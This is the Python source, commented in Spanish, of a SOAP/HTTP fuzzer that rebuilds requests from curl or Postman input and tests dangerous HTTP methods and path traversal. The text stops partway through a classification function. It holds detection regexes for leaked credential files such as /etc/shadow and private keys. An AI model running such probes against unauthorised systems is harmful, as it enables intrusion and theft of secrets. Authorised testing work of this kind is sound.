#!/usr/bin/env python3
"""
soap_fuzzer.py
--------------
Herramienta de fuzzing para microservicios SOAP (o cualquier endpoint HTTP).

Funciones:
  1. Parsea un comando `curl` y reconstruye la petición (URL, método, cabeceras, body).
  2. Fuzzing de métodos HTTP (GET/POST/PUT/DELETE/PATCH/OPTIONS/HEAD/TRACE/...).
  3. Pruebas de path traversal sobre la URL.

El análisis de resultados se basa EXCLUSIVAMENTE en cabeceras de respuesta y
códigos de estado. El body de la petición se envía tal cual viene en el curl y
el body de la respuesta NO se modifica ni se evalúa para decidir hallazgos
(solo se mide su tamaño vía Content-Length / longitud bruta como señal auxiliar).

Objetivo: detectar malas prácticas de programación / configuración, por ejemplo:
  - Métodos peligrosos habilitados (PUT, DELETE, TRACE, CONNECT).
  - Falta de 'Allow' coherente en respuestas 405.
  - Cabeceras de seguridad ausentes.
  - Divulgación de tecnología (Server, X-Powered-By, X-AspNet-Version...).
  - Path traversal reflejado en el comportamiento del servidor (status/headers).

Uso típico:
  python3 soap_fuzzer.py --curl 'curl -X POST https://host/ws -H "SOAPAction: x" -d @body.xml'
  python3 soap_fuzzer.py --curl-file peticion.txt
  cat peticion.txt | python3 soap_fuzzer.py --stdin

Dependencias: requests  (pip install requests)

AVISO: úsalo únicamente contra sistemas para los que tengas autorización explícita.
"""

import argparse
import base64
import concurrent.futures
import csv
import datetime
import getpass
import json
import os
import re
import shlex
import socket
import sys
import threading
import time
import traceback
import urllib.parse
from dataclasses import dataclass, field
from typing import Callable, Dict, List, Optional, Tuple

# Directorio del propio script: el log de errores se genera AQUÍ, para
# troubleshooting cuando la prueba no se puede ejecutar.
try:
    SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
except NameError:
    SCRIPT_DIR = os.getcwd()
ERROR_LOG_PATH = os.path.join(SCRIPT_DIR, "soap_fuzzer_error.log")


def log_error(msg: str, exc: Optional[BaseException] = None) -> None:
    """Registra un error en el log de troubleshooting (dir. del script)."""
    try:
        ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open(ERROR_LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"[{ts}] {msg}\n")
            if exc is not None:
                f.write("".join(traceback.format_exception(
                    type(exc), exc, exc.__traceback__)))
            f.write("\n")
    except OSError:
        pass  # el log de errores nunca debe romper la ejecución


def fatal(msg: str, exc: Optional[BaseException] = None, code: int = 1):
    """Imprime el error, lo registra en el log de errores y termina."""
    log_error(msg, exc)
    sys.stderr.write(f"[!] {msg}\n")
    sys.stderr.write(f"[!] Detalle registrado en: {ERROR_LOG_PATH}\n")
    sys.exit(code)


def parse_proxy(proxy_url: str) -> Tuple[str, int]:
    """Extrae (host, puerto) de una URL de proxy http(s)://host:puerto."""
    p = urllib.parse.urlsplit(proxy_url if "://" in proxy_url else "http://" + proxy_url)
    host = p.hostname
    port = p.port or (443 if p.scheme == "https" else 80)
    if not host:
        raise ValueError(f"URL de proxy inválida: {proxy_url}")
    return host, int(port)


def check_proxy_connectivity(proxy_url: str, timeout: float = 5.0) -> None:
    """
    Valida conectividad TCP con el proxy ANTES de lanzar la prueba. Si no hay
    conectividad, registra el error en el log y termina (no se ejecuta la prueba).
    """
    try:
        host, port = parse_proxy(proxy_url)
    except ValueError as e:
        fatal(f"No se pudo interpretar el proxy '{proxy_url}': {e}")
    sys.stderr.write(f"[*] Validando conectividad con el proxy {host}:{port} ... ")
    sys.stderr.flush()
    try:
        with socket.create_connection((host, port), timeout=timeout):
            pass
    except OSError as e:
        sys.stderr.write("FALLO\n")
        fatal(f"No hay conectividad con el proxy {host}:{port}. "
              f"La prueba NO se ejecutó. Verifica que el proxy (p. ej. Burp) esté "
              f"escuchando en {host}:{port}, la red/VPN y el firewall. Causa: {e}", e)
    sys.stderr.write("OK\n")

try:
    import requests
    from requests.structures import CaseInsensitiveDict
except ImportError:
    sys.exit("[!] Falta 'requests'. Instala con: pip install requests")

# Silenciar warnings de TLS cuando se usa --insecure
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# --------------------------------------------------------------------------- #
#  Colores (desactivables)
# --------------------------------------------------------------------------- #
class C:
    enabled = sys.stdout.isatty()

    @classmethod
    def _w(cls, code, s):
        return f"\033[{code}m{s}\033[0m" if cls.enabled else s

    @classmethod
    def red(cls, s):    return cls._w("91", s)
    @classmethod
    def green(cls, s):  return cls._w("92", s)
    @classmethod
    def yellow(cls, s): return cls._w("93", s)
    @classmethod
    def blue(cls, s):   return cls._w("94", s)
    @classmethod
    def cyan(cls, s):   return cls._w("96", s)
    @classmethod
    def gray(cls, s):   return cls._w("90", s)
    @classmethod
    def orange(cls, s): return cls._w("38;5;208", s)   # naranja (256 colores)
    @classmethod
    def white(cls, s):  return cls._w("97", s)         # blanco brillante
    @classmethod
    def bold(cls, s):   return cls._w("1", s)


# --------------------------------------------------------------------------- #
#  Modelo de la petición
# --------------------------------------------------------------------------- #
@dataclass
class ParsedRequest:
    url: str
    method: str = "GET"
    headers: Dict[str, str] = field(default_factory=dict)
    body: Optional[bytes] = None
    verify_tls: bool = True

    def summary(self) -> str:
        lines = [
            f"  URL     : {self.url}",
            f"  Método  : {self.method}",
            f"  Headers : {len(self.headers)}",
        ]
        for k, v in self.headers.items():
            lines.append(f"            {k}: {v}")
        if self.body:
            lines.append(f"  Body    : {len(self.body)} bytes")
        lines.append(f"  TLS     : {'verificar' if self.verify_tls else 'ignorar (insecure)'}")
        return "\n".join(lines)


# --------------------------------------------------------------------------- #
#  Parser de curl
# --------------------------------------------------------------------------- #
def parse_curl(curl_cmd: str) -> ParsedRequest:
    """Convierte una línea de comando `curl` en un ParsedRequest."""
    # Normalizar continuaciones de línea y la palabra inicial 'curl'
    curl_cmd = curl_cmd.replace("\\\n", " ").strip()
    try:
        tokens = shlex.split(curl_cmd)
    except ValueError as e:
        sys.exit(f"[!] No se pudo tokenizar el curl: {e}")

    if tokens and tokens[0] == "curl":
        tokens = tokens[1:]

    url: Optional[str] = None
    method: Optional[str] = None
    headers: Dict[str, str] = {}
    data_parts: List[str] = []
    verify_tls = True
    cookie: Optional[str] = None
    user: Optional[str] = None

    i = 0
    n = len(tokens)
    while i < n:
        t = tokens[i]

        if t in ("-X", "--request"):
            method = tokens[i + 1].upper(); i += 2; continue

        if t in ("-H", "--header"):
            raw = tokens[i + 1]
            if ":" in raw:
                k, v = raw.split(":", 1)
                headers[k.strip()] = v.strip()
            i += 2; continue

        if t in ("-b", "--cookie"):
            cookie = tokens[i + 1]; i += 2; continue

        if t in ("-u", "--user"):
            user = tokens[i + 1]; i += 2; continue

        if t in ("-A", "--user-agent"):
            headers["User-Agent"] = tokens[i + 1]; i += 2; continue

        if t in ("-e", "--referer"):
            headers["Referer"] = tokens[i + 1]; i += 2; continue

        if t in ("-d", "--data", "--data-raw", "--data-binary", "--data-ascii"):
            val = tokens[i + 1]
            if val.startswith("@"):
                path = val[1:]
                try:
                    with open(path, "rb") as f:
                        data_parts.append(f.read().decode("utf-8", "replace"))
                except OSError as e:
                    sys.exit(f"[!] No se pudo leer el archivo de datos '{path}': {e}")
            else:
                data_parts.append(val)
            i += 2; continue

        if t in ("-k", "--insecure"):
            verify_tls = False; i += 1; continue

        # Flags que ignoramos pero consumen (o no) un argumento
        if t in ("--compressed", "-s", "--silent", "-i", "--include",
                 "-L", "--location", "-v", "--verbose", "-f", "--fail",
                 "-g", "--globoff"):
            i += 1; continue
        if t in ("-o", "--output", "-w", "--write-out", "--connect-timeout",
                 "--max-time", "-m", "--resolve", "--cacert", "-x", "--proxy"):
            i += 2; continue

        # Cualquier token que parezca URL
        if t.startswith("http://") or t.startswith("https://"):
            url = t; i += 1; continue

        # Token suelto no reconocido: si aún no hay URL y parece host, úsalo
        if url is None and not t.startswith("-"):
            url = t
        i += 1

    if cookie:
        headers.setdefault("Cookie", cookie)
    if user:
        import base64
        token = base64.b64encode(user.encode()).decode()
        headers.setdefault("Authorization", f"Basic {token}")

    if url is None:
        sys.exit("[!] No se encontró URL en el comando curl.")

    # Si hay datos pero no método explícito, curl usa POST
    if method is None:
        method = "POST" if data_parts else "GET"

    body = ("&".join(data_parts)).encode("utf-8") if data_parts else None

    return ParsedRequest(
        url=url, method=method, headers=headers,
        body=body, verify_tls=verify_tls
    )


# --------------------------------------------------------------------------- #
#  Parser de colecciones Postman (v2.0 / v2.1)
# --------------------------------------------------------------------------- #
def _resolve_vars(text: Optional[str], variables: Dict[str, str]) -> Optional[str]:
    """Reemplaza {{clave}} por su valor si existe en 'variables'."""
    if not text:
        return text
    return re.sub(r"\{\{([^}]+)\}\}",
                  lambda m: str(variables.get(m.group(1).strip(), m.group(0))),
                  text)


def _postman_request(r, variables: Dict[str, str], verify_tls: bool) -> Optional[ParsedRequest]:
    """Convierte un objeto 'request' de Postman en ParsedRequest."""
    if isinstance(r, str):                       # forma abreviada: solo URL (GET)
        r = {"method": "GET", "url": r}

    method = (r.get("method") or "GET").upper()

    # ---- URL ----
    url = r.get("url")
    if isinstance(url, dict):
        raw = url.get("raw")
        if raw:
            url = raw
        else:
            host = url.get("host", "")
            host = ".".join(host) if isinstance(host, list) else host
            path = url.get("path", "")
            path = "/".join(path) if isinstance(path, list) else path
            proto = url.get("protocol", "https")
            url = f"{proto}://{host}/{path}"
    url = _resolve_vars(url, variables)

    # ---- Headers (se omiten los deshabilitados) ----
    headers: Dict[str, str] = {}
    for h in r.get("header", []) or []:
        if isinstance(h, dict) and not h.get("disabled"):
            k = h.get("key")
            if k:
                headers[_resolve_vars(k, variables)] = _resolve_vars(h.get("value", ""), variables)

    # ---- Body ----
    body = None
    b = r.get("body") or {}
    mode = b.get("mode")
    if mode == "raw":
        body = (_resolve_vars(b.get("raw", ""), variables) or "").encode("utf-8")
    elif mode == "urlencoded":
        pairs = [f"{p.get('key','')}={p.get('value','')}"
                 for p in b.get("urlencoded", []) if not p.get("disabled")]
        body = (_resolve_vars("&".join(pairs), variables) or "").encode("utf-8")
        headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
    elif mode == "formdata":
        pairs = [f"{p.get('key','')}={p.get('value','')}"
                 for p in b.get("formdata", []) if not p.get("disabled")]
        body = (_resolve_vars("&".join(pairs), variables) or "").encode("utf-8")

    if not url:
        return None
    return ParsedRequest(url=url, method=method, headers=headers,
                         body=body, verify_tls=verify_tls)


def parse_postman(path: str, variables: Optional[Dict[str, str]] = None,
                  verify_tls: bool = True) -> List[Tuple[str, ParsedRequest]]:
    """Lee una colección Postman y devuelve [(nombre, ParsedRequest), ...]."""
    variables = dict(variables or {})
    try:
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
    except (OSError, json.JSONDecodeError) as e:
        sys.exit(f"[!] No se pudo leer la colección Postman '{path}': {e}")

    # Variables definidas en la colección (no pisan las pasadas por el usuario)
    for v in data.get("variable", []) or []:
        k = v.get("key")
        if k and k not in variables:
            variables[k] = v.get("value", "")

    out: List[Tuple[str, ParsedRequest]] = []

    def walk(items, prefix=""):
        for it in items or []:
            name = it.get("name", "sin-nombre")
            full = f"{prefix}{name}"
            if "item" in it:                      # carpeta: recursión
                walk(it["item"], prefix=f"{full} / ")
            elif "request" in it:
                pr = _postman_request(it["request"], variables, verify_tls)
                if pr:
                    out.append((full, pr))

    walk(data.get("item", []))
    if not out:
        sys.exit("[!] La colección no contenía peticiones utilizables.")
    return out


def _unresolved_vars(req: ParsedRequest) -> List[str]:
    """Lista de variables {{...}} sin resolver en url/headers/body."""
    blob = req.url + " " + " ".join(f"{k}:{v}" for k, v in req.headers.items())
    if req.body:
        blob += " " + req.body.decode("utf-8", "replace")
    return sorted(set(re.findall(r"\{\{([^}]+)\}\}", blob)))


def _apply_vars(req: ParsedRequest, variables: Dict[str, str]) -> None:
    """Sustituye variables en una ParsedRequest ya construida (in-place)."""
    req.url = _resolve_vars(req.url, variables)
    req.headers = {_resolve_vars(k, variables): _resolve_vars(v, variables)
                   for k, v in req.headers.items()}
    if req.body:
        req.body = (_resolve_vars(req.body.decode("utf-8", "replace"), variables) or "").encode("utf-8")


# --------------------------------------------------------------------------- #
#  Menú interactivo
# --------------------------------------------------------------------------- #
def _prompt(msg: str, default: str = "") -> str:
    try:
        val = input(msg).strip()
    except EOFError:
        return default
    return val or default


def interactive_menu() -> Tuple[List[Tuple[str, ParsedRequest]], Optional[str]]:
    """Menú para elegir la fuente de entrada. Devuelve (targets, proxy)."""
    print(C.bold("\n==============================="))
    print(C.bold("   SOAP / HTTP Fuzzer - Menú"))
    print(C.bold("===============================\n"))
    print("  Fuente de entrada:")
    print("    1) curl directo")
    print("    2) colección de Postman (.json)")
    choice = _prompt("\n  Opción [1/2]: ", "1")

    targets: List[Tuple[str, ParsedRequest]] = []

    if choice == "2":
        path = _prompt("  Ruta de la colección .json: ")
        if not path:
            sys.exit("[!] No se indicó ruta.")
        all_reqs = parse_postman(path)
        print(C.bold(f"\n  {len(all_reqs)} peticiones encontradas:"))
        for idx, (name, pr) in enumerate(all_reqs, 1):
            print(f"    {idx:>3}) {C.cyan(pr.method):<6} {name}")
        sel = _prompt("\n  Selecciona (ej: 1,3,5  |  1-4  |  all): ", "all").lower()
        targets = _select_targets(all_reqs, sel)
    else:
        print("\n  Pega el comando curl (termina con una línea vacía):")
        lines: List[str] = []
        while True:
            try:
                ln = input()
            except EOFError:
                break
            if ln.strip() == "":
                break
            lines.append(ln)
        curl_cmd = "\n".join(lines)
        if not curl_cmd.strip():
            sys.exit("[!] No se ingresó ningún curl.")
        targets = [("curl", parse_curl(curl_cmd))]

    # Proxy: se piden IP y puerto. (Enter en IP = sin proxy.)
    print("\n  Proxy (deja la IP vacía para no usar proxy):")
    host = _prompt("    IP/host del proxy [127.0.0.1]: ", "127.0.0.1") \
        if _prompt("    ¿Usar proxy? [S/n]: ", "s").lower() in ("s", "si", "sí", "y", "yes", "") else ""
    proxy = None
    if host:
        port = _prompt("    Puerto del proxy [8080]: ", "8080")
        try:
            int(port)
        except ValueError:
            port = "8080"
        proxy = f"http://{host}:{port}"
        for _, pr in targets:
            pr.verify_tls = False  # proxy de interceptación usa su propia CA

    return targets, proxy


def _select_targets(all_reqs: List[Tuple[str, ParsedRequest]],
                    sel: str) -> List[Tuple[str, ParsedRequest]]:
    """Interpreta una selección tipo '1,3', '2-5' o 'all'."""
    if sel in ("all", "*", "todos"):
        return all_reqs
    chosen: List[int] = []
    for part in sel.replace(" ", "").split(","):
        if "-" in part:
            try:
                a, b = part.split("-", 1)
                chosen.extend(range(int(a), int(b) + 1))
            except ValueError:
                continue
        elif part.isdigit():
            chosen.append(int(part))
    picked = [all_reqs[i - 1] for i in chosen if 1 <= i <= len(all_reqs)]
    if not picked:
        sys.exit("[!] Selección vacía o inválida.")
    return picked


# --------------------------------------------------------------------------- #
#  Envío de peticiones
# --------------------------------------------------------------------------- #
@dataclass
class Result:
    label: str
    method: str
    url: str
    status: Optional[int]
    reason: str
    resp_headers: CaseInsensitiveDict
    length: int
    elapsed_ms: int
    error: Optional[str] = None
    ts: str = ""           # fecha/hora de inicio de la petición (ISO)
    payload: str = ""      # payload evaluado (si aplica)
    body_text: str = ""    # body de respuesta (solo si keep_body=True, p. ej. PoC cmdi)
    req_headers: Dict[str, str] = field(default_factory=dict)  # cabeceras enviadas
    req_body: str = ""     # body enviado (solo si FULL_CAPTURE)


# Captura completa de request/response para el --full-log (se activa en main).
FULL_CAPTURE = False
FULL_BODY_LIMIT = 8000   # bytes/caracteres a retener de cada body


def send(session: requests.Session, method: str, url: str,
         headers: Dict[str, str], body: Optional[bytes],
         verify: bool, timeout: float, label: str,
         payload: str = "", keep_body: bool = False) -> Result:
    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    start = time.perf_counter()
    req_body_str = ""
    if FULL_CAPTURE and body:
        req_body_str = body.decode("utf-8", "replace")[:FULL_BODY_LIMIT]
    try:
        r = session.request(
            method=method, url=url, headers=headers, data=body,
            verify=verify, timeout=timeout, allow_redirects=False,
        )
        elapsed = int((time.perf_counter() - start) * 1000)
        # Longitud: preferimos Content-Length declarado; si no, bytes recibidos.
        cl = r.headers.get("Content-Length")
        length = int(cl) if (cl and cl.isdigit()) else len(r.content)
        # El body se retiene para cmdi/sqli (keep_body) o para el --full-log.
        btext = ""
        if keep_body:
            btext = r.text[:20000]
        elif FULL_CAPTURE:
            btext = r.text[:FULL_BODY_LIMIT]
        req_h = dict(r.request.headers) if FULL_CAPTURE else {}
        return Result(label, method, url, r.status_code, r.reason,
                      r.headers, length, elapsed, ts=ts, payload=payload,
                      body_text=btext, req_headers=req_h, req_body=req_body_str)
    except requests.RequestException as e:
        elapsed = int((time.perf_counter() - start) * 1000)
        req_h = dict(headers) if FULL_CAPTURE else {}
        return Result(label, method, url, None, "", CaseInsensitiveDict(),
                      0, elapsed, error=str(e), ts=ts, payload=payload,
                      req_headers=req_h, req_body=req_body_str)


# --------------------------------------------------------------------------- #
#  Ejecución concurrente (hilos + intervalo entre lotes)
# --------------------------------------------------------------------------- #
_thread_local = threading.local()


def get_session(proxy: Optional[str]) -> requests.Session:
    """Una sesión requests por hilo (Session no es totalmente thread-safe)."""
    s = getattr(_thread_local, "session", None)
    if s is None:
        s = requests.Session()
        if proxy:
            s.proxies = {"http": proxy, "https": proxy}
        _thread_local.session = s
    return s


def execute_concurrent(tasks: list, worker: Callable, threads: int,
                       interval_s: float,
                       on_done: Optional[Callable] = None,
                       key_fn: Optional[Callable] = None) -> list:
    """
    Ejecuta 'worker(task)' sobre cada elemento de 'tasks'.
    Lanza en lotes de 'threads' hilos concurrentes y espera 'interval_s'
    segundos entre el fin de un lote y el inicio del siguiente.
    Devuelve los resultados en el MISMO orden que 'tasks'.

    - 'on_done(n_hechas, total)' se llama al completar cada tarea (barra de progreso).
    - 'key_fn(task)' identifica una tarea: si dos tareas comparten clave, la
      repetida NO se vuelve a ejecutar (se reutiliza el resultado del antecesor).
      Así ningún hilo repite una ejecución ya realizada.
    """
    n = len(tasks)
    results: list = [None] * n
    threads = max(1, threads)
    total_to_run = n
    done = 0
    done_lock = threading.Lock()

    # Dedupe: mapear clave -> primer índice que la ejecuta.
    seen: Dict = {}
    dup_of: Dict[int, int] = {}      # índice duplicado -> índice que sí se ejecuta
    unique_idx: List[int] = []
    for idx, task in enumerate(tasks):
        if key_fn is not None:
            k = key_fn(task)
            if k in seen:
                dup_of[idx] = seen[k]
                continue
            seen[k] = idx
        unique_idx.append(idx)
    total_to_run = len(unique_idx)

    def _progress():
        nonlocal done
        with done_lock:
            done += 1
            if on_done:
                on_done(done, total_to_run)

    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
        pos = 0
        while pos < len(unique_idx):
            batch = unique_idx[pos:pos + threads]
            futs = {}
            for idx in batch:
                fut = ex.submit(worker, tasks[idx])
                futs[fut] = idx
            for fut in concurrent.futures.as_completed(futs):
                results[futs[fut]] = fut.result()
                _progress()
            pos += threads
            if interval_s and pos < len(unique_idx):
                time.sleep(interval_s)

    # Rellenar los duplicados con el resultado del antecesor ya ejecutado.
    for dup, src in dup_of.items():
        results[dup] = results[src]
    return results


# --------------------------------------------------------------------------- #
#  Barra de progreso (hilo-segura, escribe a stderr)
# --------------------------------------------------------------------------- #
class Progress:
    def __init__(self, enabled: bool = True, width: int = 32):
        self.enabled = enabled and sys.stderr.isatty()
        self.width = width

    def update(self, done: int, total: int, prefix: str = ""):
        if not self.enabled or total <= 0:
            return
        frac = done / total
        filled = int(self.width * frac)
        bar = "#" * filled + "-" * (self.width - filled)
        sys.stderr.write(f"\r  {prefix}[{bar}] {done}/{total} ({frac*100:5.1f}%)")
        sys.stderr.flush()

    def done(self):
        if self.enabled:
            sys.stderr.write("\n")
            sys.stderr.flush()


# --------------------------------------------------------------------------- #
#  Cifrado del full-log (AES-256-GCM con clave derivada por PBKDF2) + Base64
# --------------------------------------------------------------------------- #
class FullCrypto:
    """
    Cifra cada línea del full-log con AES-256-GCM. La clave se deriva de una
    contraseña con PBKDF2-HMAC-SHA256. Cada línea = Base64(nonce(12) || ct||tag).
    La primera línea del archivo es una cabecera con los parámetros (salt,
    iteraciones) para poder descifrar después.

    Descifrado (referencia):
        # 1ª línea: '#SOAPFUZZ-ENC1 ' + Base64(JSON cabecera {salt, iter, cipher})
        # resto: por línea -> base64 -d -> nonce=primeros 12 bytes, resto=ct
        #        AESGCM(PBKDF2(password, salt, iter)).decrypt(nonce, ct, None)
    """
    MAGIC = "#SOAPFUZZ-ENC1 "
    ITERATIONS = 200_000

    def __init__(self, password: str, salt: Optional[bytes] = None):
        try:
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM
            from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
            from cryptography.hazmat.primitives import hashes
        except ImportError:
            sys.exit("[!] El cifrado del full-log requiere 'cryptography'. "
                     "Instala con: pip install cryptography")
        self._AESGCM = AESGCM
        self.salt = salt or os.urandom(16)
        kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32,
                         salt=self.salt, iterations=self.ITERATIONS)
        self.key = kdf.derive(password.encode("utf-8"))
        self.aes = AESGCM(self.key)

    def header_line(self) -> str:
        meta = {"cipher": "AES-256-GCM", "kdf": "PBKDF2-HMAC-SHA256",
                "iter": self.ITERATIONS,
                "salt_b64": base64.b64encode(self.salt).decode("ascii")}
        return self.MAGIC + base64.b64encode(
            json.dumps(meta).encode("utf-8")).decode("ascii")

    def encrypt_line(self, plaintext: bytes) -> str:
        nonce = os.urandom(12)
        ct = self.aes.encrypt(nonce, plaintext, None)
        return base64.b64encode(nonce + ct).decode("ascii")


# --------------------------------------------------------------------------- #
#  Secuencial global + log de ejecución
# --------------------------------------------------------------------------- #
class ExecLog:
    """
    Numera cada ejecución con un secuencial global (hilo-seguro) y la
    registra en un archivo de log: fecha/hora | #seq | target | tipo |
    método | status | nivel | payload.
    """
    def __init__(self, path: Optional[str], full_path: Optional[str] = None,
                 full_crypto: Optional["FullCrypto"] = None):
        self._lock = threading.Lock()
        self._seq = 0
        self.path = path
        self._fh = None
        self._full = None          # full-log (request+response+severidad)
        self.full_path = full_path
        self._crypto = full_crypto  # si está, cada línea va cifrada (AES-GCM)+Base64
        self._full_seen = set()    # dedupe por id(res): una entrada por petición
        if path:
            try:
                self._fh = open(path, "a", encoding="utf-8")
                self._fh.write("# " + "=" * 78 + "\n")
                self._fh.write(f"# Inicio de ejecución: "
                               f"{datetime.datetime.now().isoformat(timespec='seconds')}\n")
                self._fh.write("# fecha/hora | #seq | target | tipo | metodo | "
                               "status | nivel | payload\n")
                self._fh.write("# " + "=" * 78 + "\n")
                self._fh.flush()
            except OSError as e:
                sys.exit(f"[!] No se pudo abrir el log '{path}': {e}")
        if full_path:
            try:
                self._full = open(full_path, "a", encoding="utf-8")
                if self._crypto is not None:
                    # Cabecera con los parámetros de derivación para descifrar.
                    self._full.write(self._crypto.header_line() + "\n")
                    self._full.flush()
            except OSError as e:
                sys.exit(f"[!] No se pudo abrir el full-log '{full_path}': {e}")

    def record(self, target: str, tipo: str, res: Result, level: str) -> int:
        """Asigna secuencial, escribe la línea de log y devuelve el número."""
        with self._lock:
            self._seq += 1
            seq = self._seq
            status = str(res.status) if res.status else "ERR"
            payload = res.payload or res.url
            if self._fh:
                self._fh.write(
                    f"{res.ts} | #{seq:05d} | {target} | {tipo} | "
                    f"{res.method} | {status} | {LEVEL_TAG.get(level, level).strip()} | "
                    f"{payload}\n"
                )
                self._fh.flush()
            # Full-log: una entrada JSON por petición (request + response + severidad).
            if self._full is not None and id(res) not in self._full_seen:
                self._full_seen.add(id(res))
                entry = {
                    "seq": seq, "ts": res.ts, "target": target, "fase": tipo,
                    "severidad": LEVEL_TAG.get(level, level).strip(),
                    "payload": res.payload,
                    "request": {
                        "method": res.method, "url": res.url,
                        "headers": res.req_headers, "body": res.req_body,
                    },
                    "response": {
                        "status": res.status, "reason": res.reason,
                        "headers": {k: v for k, v in res.resp_headers.items()},
                        "length": res.length, "elapsed_ms": res.elapsed_ms,
                        "body": res.body_text, "error": res.error,
                    },
                }
                # Cada línea lleva el JSON de la entrada. Con clave => AES-256-GCM
                # y luego Base64 (cifrado real). Sin clave => solo Base64.
                raw = json.dumps(entry, ensure_ascii=False).encode("utf-8")
                if self._crypto is not None:
                    line = self._crypto.encrypt_line(raw)
                else:
                    line = base64.b64encode(raw).decode("ascii")
                self._full.write(line + "\n")
                self._full.flush()
            return seq

    def footer(self, stats: dict):
        if not self._fh:
            return
        with self._lock:
            self._fh.write("# " + "-" * 78 + "\n")
            for k, v in stats.items():
                self._fh.write(f"# {k}: {v}\n")
            self._fh.write("# " + "=" * 78 + "\n\n")
            self._fh.flush()

    def close(self):
        if self._fh:
            self._fh.close()
        if self._full:
            self._full.close()


# --------------------------------------------------------------------------- #
#  Análisis basado en cabeceras / status
# --------------------------------------------------------------------------- #
DANGEROUS_METHODS = {"PUT", "DELETE", "PATCH", "TRACE", "CONNECT", "MOVE", "COPY"}

SECURITY_HEADERS = [
    "Strict-Transport-Security",
    "Content-Security-Policy",
    "X-Content-Type-Options",
    "X-Frame-Options",
    "Referrer-Policy",
    "Permissions-Policy",
]

DISCLOSURE_HEADERS = [
    "Server",
    "X-Powered-By",
    "X-AspNet-Version",
    "X-AspNetMvc-Version",
    "X-Generator",
    "X-Runtime",
    "Via",
]


def _is_soap_fault(body_text: str) -> bool:
    """
    Detecta si el cuerpo de la respuesta es un SOAP Fault (el servicio devolvió
    200 pero con un error dentro del sobre). En SOAP el status HTTP suele ser 200
    para éxitos y errores por igual, así que un Fault significa que la petición
    NO fue procesada/aceptada.
    """
    if not body_text:
        return False
    b = body_text.lower()
    return ("faultcode" in b or "faultstring" in b or ":fault>" in b
            or "<fault>" in b or "error al procesar" in b)


def _looks_like_soap(body_text: str) -> bool:
    """
    ¿El cuerpo es un sobre SOAP (Envelope + Body/Response/Fault)? En un bus/ESB,
    cuando el payload de traversal se normaliza y enruta a otra operación, la
    respuesta sigue siendo un SOAP válido (no el contenido de un archivo). Por
    tanto, un cuerpo SOAP descarta la lectura de archivos (LFI).
    """
    if not body_text:
        return False
    b = body_text.lower()
    return ("envelope" in b and ("<soap" in b or ":body>" in b or "schemas.xmlsoap.org" in b)
            and ("response" in b or "fault" in b or ":body>" in b))


def _is_validation_error(body_text: str) -> bool:
    """
    Detecta un error de validación de esquema (XSD / Spring-WS), p. ej.
    'Validation error' o 'cvc-datatype-valid'. Significa que el servicio
    RECHAZÓ la entrada por tipo/formato (validación correcta), no que haya SQLi.
    """
    if not body_text:
        return False
    b = body_text.lower()
    return ("validation error" in b or "cvc-datatype" in b or "cvc-" in b
            or "validationerror" in b or "schemavalidation" in b)


# Firmas de contenido de archivos del sistema (evidencia de LFI confirmada).
FILE_LEAK_SIGNATURES = [
    (r"root:.?:0:0:", "/etc/passwd (root:...:0:0:)"),
    (r"daemon:.*:/usr/sbin", "/etc/passwd (daemon)"),
    # /etc/shadow: el 2º campo es el hash de contraseña ($1$/$5$/$6$/$y$/$2a$...)
    # o '*'/'!' (cuenta bloqueada). Se detecta el hash entre ':' (estructura de
    # shadow: usuario:HASH:ultimo_cambio:...), que NO aparece en /etc/passwd.
    (r"root:[*!]?\$[0-9a-z]{1,3}\$", "/etc/shadow (hash de root)"),
    (r":\$(1|5|6|y|2[aby]?)\$[./A-Za-z0-9]{8,}:", "/etc/shadow (hash de contraseña)"),
    # /etc/group: entradas de grupos del sistema (nombre:x:gid:miembros).
    (r"\b(root|sudo|wheel|docker|adm|shadow):x:\d+:", "/etc/group"),
    # /etc/hosts: mapeo de localhost.
    (r"127\.0\.0\.1\s+localhost", "/etc/hosts"),
    (r"::1\s+(localhost|ip6-localhost)", "/etc/hosts (IPv6)"),
    (r"-----BEGIN (RSA|OPENSSH|EC|DSA) PRIVATE KEY-----", "clave privada"),
    (r"-----BEGIN CERTIFICATE-----", "certificado"),
    (r"<web-app", "web.xml (<web-app>)"),
    (r"<servlet-mapping", "descriptor web.xml"),
    (r"\[global\]", "config .ini/.cfg ([global])"),
    (r"for 16-bit app support", "win.ini"),
    (r"\[boot loader\]", "boot.ini"),
    (r"<tomcat-users", "tomcat-users.xml"),
    (r"<datapower", "config DataPower"),
    (r"ssh-rsa AAAA", "authorized_keys"),
]


def _file_leak_evidence(body_text: str) -> str:
    """Devuelve la descripción de la firma de archivo hallada en el body, o ''."""
    if not body_text:
        return ""
    for rx, desc in FILE_LEAK_SIGNATURES:
        if re.search(rx, body_text, re.IGNORECASE):
            return desc
    return ""


def classify_method(res: Result) -> Tuple[str, List[str], str, str]:
    """
    Devuelve (nivel, notas, justificación, remediación).
    justificación y remediación se completan para hallazgos Alto/Medio.
    """
    notes: List[str] = []
    whys: List[str] = []
    fixes: List[str] = []
    level = "info"

    if res.error:
        return "error", [res.error], "", ""

    code = res.status or 0
    accepted = code < 400 or code in (401, 403)
    # En SOAP, un 200 con Fault = la petición NO fue aceptada (error en el sobre).
    is_fault = _is_soap_fault(res.body_text)

    if res.method in DANGEROUS_METHODS and code < 400:
        if is_fault:
            # Falso positivo típico en SOAP: HTTP 200 pero el servicio respondió
            # un Fault, es decir el verbo peligroso NO fue procesado.
            notes.append(f"{res.method}: HTTP {code} pero la respuesta es un SOAP Fault "
                         f"(el método no fue aceptado; es el error estándar del servicio).")
        else:
            level = "high"
            notes.append(f"Método peligroso {res.method} aceptado (status {code}).")
            if res.method == "CONNECT":
                whys.append(f"El servidor respondió {code} a CONNECT. CONNECT solicita abrir "
                            f"un túnel TCP; si el host lo acepta puede ser abusado como proxy "
                            f"para pivotar hacia otros servicios internos (SSRF/relay). "
                            f"Verifica que la respuesta provenga del servidor y no de un proxy "
                            f"intermedio, que respondería CONNECT por su cuenta.")
